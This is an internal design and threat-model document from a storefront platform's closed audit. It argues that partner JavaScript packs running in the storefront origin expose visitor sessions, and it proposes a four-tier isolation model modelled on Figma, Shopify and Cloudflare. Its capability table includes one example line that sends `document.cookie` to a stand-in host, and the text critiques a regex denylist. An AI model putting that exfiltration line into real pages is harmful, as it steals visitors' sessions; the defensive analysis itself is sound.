> **CLOSED AUDIT — deprecated 2026-12-04.** This document belongs to the code-quality audit programme, now closed.
> Do not pick work from it, do not reopen findings, and do not treat its status as current.
> Final state and rules: `docs/AUDITS-CLOSED.md` · current backlog: `docs/2026-12-04/RFC-BACKLOG-VERIFIED.md`.

---

# 09 — What the pack finding means, and the four-tier trust model

**Date:** 2026-11-26 · **Question:** "What does the public-SDK blocker actually mean — and how do other platforms solve this
pattern, so we can do it better?"
**Short answer:** it means a partner's code runs with the same powers as your own storefront code, on a customer's
session. The industry answer is not a better filter — it is **tiering by blast radius**, with the safe tier as the
default and the dangerous tier only under a contract.

---

## 1. What it means, in plain language

Your storefront is a web page. A "pack" is JavaScript a partner (or a tenant admin) writes, which your platform
compiles and serves from a public URL, and which the storefront then loads and runs **in the same page**, as if it
were your code.

That is the whole issue. When code runs in the same page, the browser gives it everything the page has:

| It can | Concretely |
|---|---|
| read the visitor's session | cookies and `localStorage` for that origin — login token included |
| read what the visitor types | address, phone, anything in a form, before it is submitted |
| act as the visitor | `fetch('/api/...')` with their cookies; place orders, change the account |
| rewrite the page | replace the payment button, hide the price, inject a fake login |
| exfiltrate | `new Image().src = 'https://x.example/?' + document.cookie` — no `fetch` needed |
| persist | service worker or cache poisoning, so it survives a reload |

The five-regex denylist (`child_process`, `node:fs`, `eval(`, `Function(`) does not change any of that. The code is
**already** arbitrary JavaScript — it does not need `eval` to call `fetch`, and it does not need `Function` to read
`document.cookie`. Blocking those strings is like checking a visitor's pockets for a key while leaving the door open.
Import allowlists help at build time, but the runtime still has the page.

**The consequence is asymmetric.** One compromised partner account, one stolen tenant-admin token, or one bad update
to a popular pack means every visitor of every store using that pack is exposed — silently, with no error, and with
your brand on the page. That is not a bug in a feature; it is the feature.

**The docs already know this.** `docs/2026-07-25/TENANT-MF-SECURITY.md:11-24` states it plainly: tenant code "is **not**
sandboxed in an iframe or separate origin today", a malicious merchant "can ship JS that runs in customers' browsers",
and the same document lists "iframe sandbox — not used" and "CSP — not tenant-specific yet" as gaps
(`:96-103`). The design was written in July and never enforced. That is why this is a decision to make now, not a
discovery.

**The one-sentence rule worth adopting:**

> **No third-party JavaScript executes in the storefront origin. Code that can touch a customer's page runs only
> inside a boundary the browser enforces.**

---

## 2. How everyone else actually does it

The pattern is consistent across mature ecosystems: **the safe tier is declarative, the middle tier is isolated, and
the trusted tier is a contract — not a filter.**

| Platform | Safe tier | Middle tier | Dangerous tier | Lesson for us |
|---|---|---|---|---|
| **Figma** | — | Plugin code runs in a **minimal JS environment with no DOM**, originally an `<iframe>` with a null origin, later a **JavaScript VM compiled to Wasm** (QuickJS) after their Realms shim had a security vulnerability | — | Figma tried the browser boundary first *because* it is browser-guaranteed; it moved to a VM for **performance and API shape**, not because the iframe was unsafe. Their own conclusion: "JavaScript doesn't have to be dangerous — Browser APIs are dangerous" ([Figma](https://www.figma.com/blog/how-we-built-the-figma-plugin-system/)) |
| **Shopify** | **Liquid themes** — a template language; no arbitrary JS | **Functions** — compiled to **WebAssembly**, JSON in / JSON out, **never invoked by URL**, Shopify calls them ([Shopify](https://shopify.dev/docs/apps/build/functions)) | Apps run on the **partner's own origin** with OAuth scopes | The most economically successful commerce extension model uses **no partner JS on the storefront at all** |
| **Cloudflare** | — | **Workers for Platforms**: each customer gets an isolate; **untrusted mode is the default**, with an isolated cache and no `request.cf` ([Cloudflare](https://developers.cloudflare.com/cloudflare-for-platforms/workers-for-platforms/reference/worker-isolation/)) | "Trusted mode" — explicit opt-in, only when you control all the code | The dangerous mode exists, but it is **named and gated**, not the default |
| **VS Code** | — | — | **No sandbox at all**: "The extension host has the same permissions as VS Code itself" — file system, network, processes ([VS Code](https://code.visualstudio.com/docs/configure/extensions/extension-runtime-security)) | They compensate with **publisher trust, signing, malware scanning, allowed-extension policy**. It is a *trust* model, and they say so |
| **Atlassian Forge** | Declarative UI kit | FaaS functions with **scoped APIs** ([Forge](https://developer.atlassian.com/platform/forge/runtime-reference/)) | Containers (preview) | Platform-mediated capability access, not ambient authority |
| **WordPress** | — | — | Plugins run as PHP **with the site's database credentials** | The ecosystem's permanent security tax; the counter-example |

Two things follow.

**First, the tiers are chosen by blast radius, not by trust in the author.** Figma does not ask "is this plugin
honest?" — it asks "what can this plugin reach?" The answer is enforced structurally.

**Second, nobody who succeeded lets arbitrary third-party React run in the host page.** Shopify's storefront is the
proof: the largest commerce extension ecosystem in the world is built on Liquid (declarative) and Wasm (deterministic),
with partner code on partner origins. Your current pack system is the one design in this table that no mature platform
ships.

---

## 3. Why this matters less than it looks for enterprise partners

The fear is "enterprise partners need to write code, so we need packs". In practice, what they ask for is three things:

| Partner need | What it actually requires | Needs page-level JS? |
|---|---|---|
| "A custom section on our storefront — a size guide, a B2B price table, a locations block" | A **declarative** section: JSON layout + design tokens + a data query | **No** |
| "Sync our ERP / CRM / tax engine" | Server-side integration: capability + webhook + credential | **No** |
| "Custom pricing, eligibility, checkout rules" | Server-side logic: capability, or a **Wasm** step (already the direction in `RFC-WORKFLOW-007`) | **No** |
| "A genuinely novel interactive widget we can't express" | Isolated UI (iframe) | Yes — and it should be isolated |

Roughly **80% of the demand is the first row** — and the platform already has the machinery for it: the JSON layout
document, the catalog of components, `$state` content binding. A "declarative pack" is a **JSON bundle plus a schema**,
not a build pipeline.

There is also an operational argument. Same-origin packs put partner bugs in **your** page: their exception hits your
error rate, their slow loop hits your Core Web Vitals, their `console.log` is in your visitor's console, and your
support team cannot tell whose code broke. An isolated pack has a clean error boundary and a per-pack attribution
label. For an enterprise contract, that separation is worth more than the API freedom.

---

## 4. The four-tier model

```
T0  Declarative pack        JSON + tokens + queries          no code executes            ~80% of demand
T1  Reviewed pack           signed bundle, same origin       contract + canary + kill    enterprise, private
T2  Isolated UI pack        iframe, opaque origin, postMessage   browser-enforced       truly novel UI
T3  Server logic            capability / Wasm step           server-side only          integrations, pricing
```

### T0 — Declarative pack (the default, and the answer for most partners)

A pack is a versioned JSON document:

```json
{
  "name": "@acme/size-guide",
  "version": "1.2.0",
  "catalogVersion": 3,
  "sections": [{ "type": "SizeGuide", "props": { "source": "$content.size-chart" } }],
  "tokens": { "accent": "#0b6" }
}
```

- Rendered by **platform** components, from **platform** props — no build, no bundle, no execution.
- Validated at publish against the catalog version, exactly like any layout.
- Composable with the editor and the agent: a partner section behaves like a built-in block.
- **This is the tier to sell to enterprise partners first.** It has no trust problem, no CSP problem, and it is the
  only tier that keeps the "set up by an agent, run by the owner" promise intact.

**Cost:** 2–3 weeks (pack manifest, validator, `@noname/pack` CLI, registry, docs). **Risk:** near zero.

### T1 — Reviewed pack (enterprise contract, not marketplace)

For a named partner who genuinely needs React: a **signed bundle from a private registry**, allowed only after review.

- Build happens in your CI (or theirs) with an **import allowlist**; the bundle is signed (the repo already has a
  `signing` package); the manifest hash is **verified before load** — today it is used only as a cache key.
- Same-origin, because the contract trades isolation for capability. Say that out loud in the contract.
- Canary + per-pack kill switch + rollback to the previous signed version.
- **Never** a public marketplace tier. The moment it is public, it is T2 or nothing.

**Cost:** 2–3 weeks on top of T0 for signing, verification, policy and kill switch. **Risk:** contractual, not technical
— which is the point: you know who to call.

### T2 — Isolated UI pack (third-party, marketplace, unknown authors)

An iframe with an **opaque origin** (`sandbox="allow-scripts"`, never `allow-same-origin`), a unique hostname per pack,
and a `postMessage` capability API. This is Figma's attempt #1 and the browser guarantees it.

- The pack cannot read cookies, cannot see the parent DOM, cannot call your API with the visitor's session.
- Everything it needs comes through an explicit, versioned message protocol: `getContent`, `addToCart`, `track` —
  each mapped to a capability and permission-checked **server-side**.
- SEO-critical content cannot live here; render a server-side declarative fallback (T0) for crawlers.
- Accept the costs Figma found: async API, serialized data at the boundary, no shared React. They are the price of a
  real boundary.

**Cost:** 4–6 weeks (host, protocol, per-pack origin, preview, error attribution). **Risk:** performance and DX, not
security.

### T3 — Server logic

Not the browser at all. Capabilities already exist and are the right home for integrations. Tenant compute, when it
arrives, is **Wasm** per `RFC-WORKFLOW-007` — deterministic, no ambient I/O, replayable. That RFC and this one agree:
the browser is the wrong place for logic.

**T3 is already built, and that is the point.** `POST /api/capabilities/:name` is permission-gated, checks that the
extension is installed, and has durable idempotency (`capabilities/routes.ts:26-134`); commerce logic already runs
server-side in `packages/verticals`. Nothing in T3 needs a new subsystem. What is missing is only that partners have no
clean way to *declare* "this section calls this capability" — which the action-contract table in
`packages/catalog/src/action-contracts.ts` is already shaped to express.

### The objection: "it is their own tenant — they can do what they want"

This is the strongest counter-argument, so it deserves a precise answer. It is **half right**, and the half it gets
wrong is the important half.

**Right:** a partner's pack is scoped to that partner's tenant. `setManifest(orgId, …)` is per org
(`tenant/routes/catalog.ts:38-51`), so it does not silently appear on someone else's storefront. And a tenant admin can
already damage their own site with bad content — nobody needs protecting from that.

**Wrong, in three ways:**

1. **The code does not run on the partner's computer. It runs on their customers' browsers.** The affected person is a
   third party who never agreed to run partner code and cannot see it. "It is their own site" describes the *tenant*;
   it does not describe the *visitor*, whose cookie, session and typed-in address are what the code can reach.
2. **The origin is yours.** The page is served from a domain the platform operates, with the platform's CSP, TLS and
   cookies. When a pack skims a checkout form, the breach is reported against **your** domain, and as processor for
   that customer data you are in the notification chain — regardless of who wrote the line that did it.
3. **"Only their tenant" is a large blast radius, and it is designed to grow.** One tenant can have 100k visitors; and
   `CatalogManifest` already has a `marketplace?: CatalogManifestRemote[]` field (`tenant/ports.ts:15`) — the moment a
   pack is enabled by more than one tenant, one author's bad update reaches all of their visitors at once. The
   `marketplace` field means sharing is not hypothetical; it is in the type.

There is also a fourth, less obvious one: the **build** runs on your server (Rspack in a temp directory, not a
container), so a hostile pack is not only a browser problem.

**But the objection is right about the conclusion it implies:** cross-tenant *data* theft is not the main vector here,
so the fix is not "block customization". The fix is to **bound the authority, not the expression**:

| They want | Needs visitor-session authority? | Tier |
|---|---|---|
| Any layout, any content, any section design | No | T0 — unlimited |
| Pricing, eligibility, integrations, sync | No — runs on their data, server-side | T3 — unlimited within their tenant |
| A genuinely novel interactive widget | Yes, if same-origin | T2 — isolated, or T1 by contract |
| Reading the visitor's cookie "for convenience" | Yes | **Never** — this is the line |

Shopify is the proof that this is not a limitation on customization: merchants can rebuild an entire storefront in
Liquid, and the richest app ecosystem in commerce exists, **without** merchant JavaScript running in the storefront
origin. Freedom of expression is not the same thing as ambient authority.

So "they can do what they want" is the right product promise — as long as it is written as *what they can build*, not
*what their code can reach*. T0 and T3 give the first without the second. T1 is where you knowingly trade the second
for a signature and an indemnity clause.

### The case where the objection is fully right: self-hosting

There is one deployment where "it is their site, they can do what they want" is not half true — it is **entirely**
true: when the partner **runs the platform on their own infrastructure and their own domain**. That is the OSS
self-hosted model in `DECISIONS-AND-SCOPE.md` D1. There, the partner *is* the operator: it is their origin, their
visitor data, their breach notification, their liability. Giving them T1-style same-origin packs is not a platform
risk — it is a configuration choice in their own estate, exactly as WordPress gives a self-hoster plugin execution.

The tiering in this document therefore applies to **instances whose origin the platform operates** — every managed
single-tenant deployment — and to **anything the platform distributes** (a marketplace, a shared pack registry, a
"recommended packs" list). Two rules keep the boundary honest:

1. **Trust does not travel with the artifact.** A pack that is acceptable in a partner's self-hosted instance does not
   become acceptable in your managed instance, in another tenant, or in a marketplace because "they already run it".
2. **The distribution channel decides the tier, not the author.** If you ship the bundle, you own the blast radius; if
   they self-host and self-distribute, they do.

That is the cleanest way to give partners what they want: **self-host = full control; managed = bounded authority**.

### "We are a platform — they are responsible for their site and their customers"

Commercially, yes. Operationally, not entirely — and the difference is the whole argument.

It is normal and correct to allocate responsibility in the contract: the tenant owns its storefront, its offers, its
prices, its customer relationship and its content. That is what a platform agreement does, and it is the same posture
Shopify takes with merchants.

But three things do **not** move because a contract says so:

1. **Control.** You operate the origin, the cookies, the session, the API and the build server. Security follows
   control. A contract can say "the tenant is liable for the pack", but it cannot stop the pack from reading
   `document.cookie` at runtime — only a technical boundary can.
2. **Data-protection duties attach to facts, not labels.** Whether you are a controller or a processor for a tenant's
   customers is decided by who determines the purposes and means of the processing, not by what the ToS calls you.
   Hosting and serving their customers' data makes you a processor with statutory obligations — security, breach
   notification, records — which can be *allocated* between you and the tenant but not *eliminated*. (Specifics depend
   on jurisdiction; this is a counsel question, not an engineering one.)
3. **Compiling and serving a pack is an active act, not passive hosting.** Hosting safe harbours (the EU DSA, US
   §230) protect a platform that hosts third-party content and acts on notice; they are a poor fit for a platform that
   deliberately **compiles third-party code and executes it in its own origin**. A notice-and-takedown process does not
   undo a session theft that already happened.

And "their customers are not our customers" is true commercially, not operationally: you still process their personal
data, the page is served from your domain unless it is fully white-labelled, and payment fields rendered on that page
sit inside your PCI scope regardless of which pack drew them.

**So the two questions separate cleanly:**

| Question | Who answers | Instrument |
|---|---|---|
| Who is responsible for the storefront, the offer, the customer? | The tenant | Contract (ToS/DPA) |
| Who can prevent a pack from reading a visitor's session? | **You** — you own the origin | Engineering (CSP, isolation, signing) |
| Who carries the breach if it happens anyway? | Both, in proportions a contract can set | Contract + insurance |

That is why T1 is **contract *and* signature *and* kill switch** — not contract instead of controls. The contract
allocates the consequence; the controls prevent the incident. A platform that only has the first is one bad pack away
from testing whether its indemnity clause works.

---

## 5. What to do, in order

**Week 0–1 — stop the bleeding (no new features).**
1. Add a real CSP to the storefront (nonce-based `script-src`, explicit `connect-src`, `frame-ancestors`).
2. Verify the pack bundle signature/hash before `registerRemotes` — the manifest hash is already stored; use it.
3. Add an **import allowlist** to the bundler; drop the pretence that five regexes are a sandbox.
4. Split the publish permission (`catalog:publish`) from `tenant:manage`, and log who published what.
5. Put the current pack endpoint behind an explicit "unreviewed" flag and turn it **off** for any tenant not under
   contract.

**Week 2–4 — T0 declarative packs.** Manifest, validator, CLI, registry, one reference partner section. This is the
feature enterprise partners actually asked for.

**Week 5–9 — T2 iframe host** for genuinely novel UI, with the message protocol and server-side capability checks.

**Week 10+ — T1 private registry** with signing, canary, kill switch and the contract template.

**Do not** do these: improve the denylist (unwinnable); run QuickJS in the page for React components (Figma's VM exists
because their API needed synchronous document access at scale — your components do not); rely on module-federation
chunk hashes as integrity (they are cache keys, not signatures).

---

## 6. Enterprise partner DX checklist

Because "they will need debugging" is the real operational question, and isolation is what makes it answerable:

| Need | How the tier provides it |
|---|---|
| Local dev with their own tenant data | `noname pack dev` — mock catalog + local renderer (T0), iframe host locally (T2) |
| Preview before publish | branch preview URL per pack, pinned catalog version |
| Readable stack traces | **T0**: none needed. **T2**: source maps loaded inside the iframe, errors tagged with pack id/version and streamed to the partner |
| "Why didn't my block render?" | publish-time validation report + an eval check (`M5.vocabulary`) as a mandatory gate |
| Blast-radius control | capability scopes on the message protocol; server-side permission checks |
| Rollback | version pinning + pointer per tenant (already built) |
| Support boundary | per-pack error rate and latency attribution, so your on-call knows whose bug it is |

---

## 7. The decision to record

> **D8 — Third-party code never executes in the storefront origin.** Packs are **declarative** by default (T0).
> UI that genuinely needs code runs in a **browser-enforced sandbox** (T2). Same-origin code (T1) exists only under a
> named contract, with a signed bundle and a kill switch. The pack denylist is not a security control.

This is the same shape as Figma (VM/iframe), Shopify (Liquid/Wasm/origin), Cloudflare (untrusted namespace default)
and VS Code (publisher trust, stated as trust rather than isolation). It is not a novel design — which is exactly why
it is safe to adopt.

**The SDK can still ship in parallel.** The spec SDK (typed builders emitting layout documents) and the runtime SDK
(capabilities + content) need **no** pack execution at all. Only the pack tier waits for this decision — and the
declarative tier is the one that unlocks the partner ecosystem anyway.

---

## Sources

**In-repo**
- `docs/2026-07-25/TENANT-MF-SECURITY.md:11-24` — trust model and the same-origin admission
- `docs/2026-07-25/TENANT-MF-SECURITY.md:96-103` — CSP and iframe gaps
- `packages/server/src/domains/tenant/adapters/bundler.ts:9-31` — the five-regex denylist, 100 KB cap, 120 s timeout
- `packages/server/src/domains/tenant/adapters/r2.ts:37-53` — public bundle base URL
- `packages/client/src/catalog-loader.ts:94-107,174-188` — remotes loaded and merged into the host registry
- `docs/2026-11-25/RFC-WORKFLOW-007-TENANT-CODE-SANDBOX.md` — the server-side Wasm decision (adjacent, consistent)
- `docs/2026-11-25/eval/08-spec-sdk-composition.md` — why the spec SDK needs no pack execution

**External**
- [Figma — How to build a plugin system on the web and also sleep well at night](https://www.figma.com/blog/how-we-built-the-figma-plugin-system/)
- [Figma — An update on plugin security](https://www.figma.com/blog/an-update-on-plugin-security/) (Realms shim vulnerability)
- [Shopify — About Shopify Functions](https://shopify.dev/docs/apps/build/functions)
- [Cloudflare — Worker isolation (untrusted mode is the default)](https://developers.cloudflare.com/cloudflare-for-platforms/workers-for-platforms/reference/worker-isolation/)
- [VS Code — Extension runtime security](https://code.visualstudio.com/docs/configure/extensions/extension-runtime-security)
- [Atlassian Forge — Runtimes](https://developer.atlassian.com/platform/forge/runtime-reference/)
